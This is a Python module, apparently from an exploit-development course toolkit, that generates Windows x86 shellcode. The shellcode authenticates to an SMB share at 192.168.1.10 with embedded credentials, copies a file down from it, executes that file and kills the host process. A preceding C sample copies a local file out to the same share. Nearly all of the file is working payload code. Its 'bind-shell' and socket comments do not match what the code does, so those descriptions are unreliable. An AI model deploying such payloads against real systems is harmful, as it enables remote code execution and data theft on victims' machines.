"""Bring-your-own-shellcode example for ``shellcoder-v2.py --custom``.

This wrapper demonstrates the custom-module contract while reusing the
educational bind-shell builder as a starting point for further changes.
"""

'''
#include <windows.h>
#include <winnetwk.h>
#include <stdio.h>

#pragma comment(lib, "mpr.lib")

int main(void)
{
    NETRESOURCEA nr;
    DWORD rc;

    ZeroMemory(&nr, sizeof(nr));
    nr.dwType       = RESOURCETYPE_DISK;   // 0x00000001
    nr.lpLocalName  = NULL;                // no drive letter
    nr.lpRemoteName = (LPSTR)"\\\\192.168.1.10\\share";
    nr.lpProvider   = NULL;

    // Connect using explicit credentials.
    // Use NULL, NULL for an anonymous/guest share.
    rc = WNetAddConnection2A(
            &nr,
            "P@ssw0rd!",                  // password
            "osed",                       // username
            CONNECT_TEMPORARY);           // 0x00000004

    printf("WNetAddConnection2A: %lu\n", rc);
    if (rc != NO_ERROR)
        return 1;

    // Copy local file -> SMB share via UNC path.
    if (!CopyFileA(
            "C:\\Windows\\Temp\\local.txt",
            "\\\\192.168.1.10\\share\\remote.txt",
            FALSE)) {                     // overwrite if exists
        printf("CopyFileA failed: %lu\n", GetLastError());
    } else {
        printf("CopyFileA succeeded\n");
    }

    // Disconnect the UNC connection.
    WNetCancelConnection2A(
        "\\\\192.168.1.10\\share",
        0,
        TRUE);                            // force

    return 0;
}

Mapped-drive variant:
If you want Z: instead of a direct UNC copy:
nr.dwType      = RESOURCETYPE_DISK;
nr.lpLocalName = (LPSTR)"Z:";
nr.lpRemoteName = (LPSTR)"\\\\192.168.1.10\\share";

WNetAddConnection2A(&nr, "P@ssw0rd!", "osed", CONNECT_TEMPORARY);

CopyFileA("C:\\Windows\\Temp\\local.txt",
          "Z:\\remote.txt",
          FALSE);

WNetCancelConnection2A("Z:", 0, TRUE);
'''

from shellcode.payload_utils import (
  flatten_asm,
  format_shellcode_asm,
)
from shellcode.push_string import push_string
from shellcode.shellcode_helper import ShellcodeHelper

def copy_file_exec_auth_shellcode(username, password, remote_name, remote_url, local_file_path, bad_bytes=None):
  """Return bind-shell assembly using the standard custom-module signature.

  """
  var = ShellcodeHelper(bad_bytes=bad_bytes)

  # Add functions
  f_copy_file_a = "CopyFileA" # kernel32.dll
  f_term_process = "TerminateProcess" # kernel32.dll
  f_create_process = "CreateProcessA" # kernel32.dll

  f_wnet_add_connection2a = "WNetAddConnection2A" # mpr.dll
  f_wnet_cancel_connection2a = "WNetCancelConnection2A" # mpr.dll

  for function_name in (
        f_copy_file_a,
        f_create_process,
        f_term_process,
        f_wnet_add_connection2a,
        f_wnet_cancel_connection2a
    ):
        var.add(function_name)

  # Add variables as needed

  v_remote_file_url = "szURL"
  v_local_file_path = "szFileName"

  v_startup_info = "lpStartupInfo"
  v_proc_info = "lpProcessInformation"

  v_username = "username"
  v_password = "password"

  v_remote_name = "remote_name"

  v_net_resource_struct = "net_resource_struct"

  var.add(v_remote_file_url)
  var.add(v_local_file_path)
  var.add(v_remote_name)
  var.add(v_username)
  var.add(v_password)

  var.add(v_proc_info, reserve=0x20)
  var.add(v_startup_info, reserve=0x44)

  '''
  typedef struct _NETRESOURCEA {
      DWORD dwScope;
      DWORD dwType;
      DWORD dwDisplayType;
      DWORD dwUsage;
      LPSTR lpLocalName;
      LPSTR lpRemoteName;
      LPSTR lpComment;
      LPSTR lpProvider;
  } NETRESOURCEA, *LPNETRESOURCEA;
  
  size = 4 * 8 = 32 = 0x20
  '''
  var.add(v_net_resource_struct, reserve=0x20)

  asm = [
    "start:",
    var.get_esp_setup()                    , # reserve scratch space for variables and temporary structures
    var.get_clear_variables()              , # zero the stack-backed variable area
    var.get_common_shellcode()             , # locate kernel32 and bootstrap resolver helpers

    # Directly after the common shellcode, the find function routine will look in kernel32.dll until the
    # next library is loaded
    "   resolve_symbols_kernel32:         ",
    var.find_function(f_term_process)      ,
    var.find_function(f_create_process),
    var.find_function(f_copy_file_a),

    "   load_mpr_dll:                     ",
    var.load_library("mpr.dll"),

    "   resolve_symbols_mpr:              ",
    var.find_function(f_wnet_add_connection2a),
    var.find_function(f_wnet_cancel_connection2a),

    "   create_remote_name:               ",
    push_string(remote_name, target_reg="esi"),
    var.write_var(v_remote_name, reg_src="esi"),
    # create the _NETRESOURCEA struct
    "   create_net_resourcea_struct:      ",
    "   xor eax, eax                      ",
    var.write_var(v_net_resource_struct, "eax", 0x00),  # offset 0x00: dwScope = 0
    "   inc eax                           ",
    var.write_var(v_net_resource_struct, "eax", 0x04),  # offset 0x04: dwType = RESOURCETYPE_DISK = 1
    "   xor eax, eax                      ",
    var.write_var(v_net_resource_struct, "eax", 0x08),  # offset 0x08: dwDisplayType = 0
    var.write_var(v_net_resource_struct, "eax", 0x0C),  # offset 0x0C: dwUsage = 0
    var.write_var(v_net_resource_struct, "eax", 0x10),  # offset 0x10: lpLocalName = 0

    var.read_var(v_remote_name, reg_dst="esi"),
    var.write_var(v_net_resource_struct, "esi", 0x14),  # offset 0x14: remote_name
    var.write_var(v_net_resource_struct, "eax", 0x18),  # offset 0x18: lpComment = 0
    var.write_var(v_net_resource_struct, "eax", 0x1C),  # offset 0x1C: lpProvider = 0

    "   create_credentials:             ",
    push_string(username, target_reg="esi"),
    var.write_var(v_username, reg_src="esi"),
    push_string(password, target_reg="esi"),
    var.write_var(v_password, reg_src="esi"),

    # WNetAddConnection2A(&nr, password, username, CONNECT_TEMPORARY)
    "   call_f_wnet_add_connection2a:   ",
    "   xor eax, eax                    ",
    "   add al, 0x4                     ",
    "   push eax                        ",
    var.push_var_value(v_username),
    var.push_var_value(v_password),
    var.push_var_address(v_net_resource_struct),
    var.call_function(f_wnet_add_connection2a),

    "   create_file_paths:              ",
    push_string(local_file_path, target_reg="esi"),
    var.write_var(v_local_file_path, reg_src="esi"),
    push_string(remote_url, target_reg="edi"),
    var.write_var(v_remote_file_url, reg_src="edi"),

    "   call_copy_file_a:                    ",
    "       xor eax, eax                     ",
    "       push eax                         ",
    var.push_var_value(v_local_file_path, "ebx"),
    var.push_var_value(v_remote_file_url, "ebx"),
    var.call_function(f_copy_file_a),

    # WNetCancelConnection2A(remote, 0, TRUE)
    "   call_f_wnet_cancel_connection2a:   ",
    "   xor eax, eax,                      ",
    "   inc eax                            ",
    "   push eax                           ",
    "   dec eax                            ",
    "   push eax                           ",
    var.push_var_value(v_remote_name),
    var.call_function(f_wnet_cancel_connection2a),

    "   create_startupinfoa:                 ",  # set cb and STARTF_USESTDHANDLES in STARTUPINFOA
    "       xor eax, eax                    ;",
    "       mov al, 0x44                    ;",
    var.write_var(v_startup_info, "eax", 0x00),  # offset 0x00: cb = sizeof(STARTUPINFOA)
    "       add al, 0xBB                    ;",  # eax = 0xFF
    "       inc eax                         ;",  # eax = 0x100
    var.write_var(v_startup_info, "eax", 0x2C),  # offset 0x2C: dwFlags = 0x100

      "   call_createprocessa:                 ",  # spawn cmd.exe with inherited stdio redirected to the socket
      var.push_var_address(v_proc_info),  # lpProcessInformation = ptr to v_proc_info
      var.push_var_address(v_startup_info),  # lpStartupInfo = ptr to v_startup_info
      "       xor eax, eax                    ;",
      "       push eax                        ;",  # lpCurrentDirectory = NULL
      "       push eax                        ;",  # lpEnvironment = NULL
      "       push eax                        ;",  # dwCreationFlags = NULL
      "       inc eax                         ;",  #
      "       push eax                        ;",  # bInheritHandles = TRUE
      "       dec eax                         ;",  #
      "       push eax                        ;",  # lpThreadAttributes = NULL
      "       push eax                        ;",  # lpProcessAttributes = NULL
      var.push_var_value(v_local_file_path, "ebx"),
      "       push eax                        ;",  # lpApplicationName = NULL
      var.call_function(f_create_process),
    "   exec_shellcode:                   ",  # terminate the original thread/process context after the child is created
        "       xor ecx, ecx             ;",
        "       push ecx                 ;",
        "       push 0xffffffff          ;",
        var.call_function(f_term_process),
  ]
  return format_shellcode_asm("\n".join(flatten_asm(asm)))
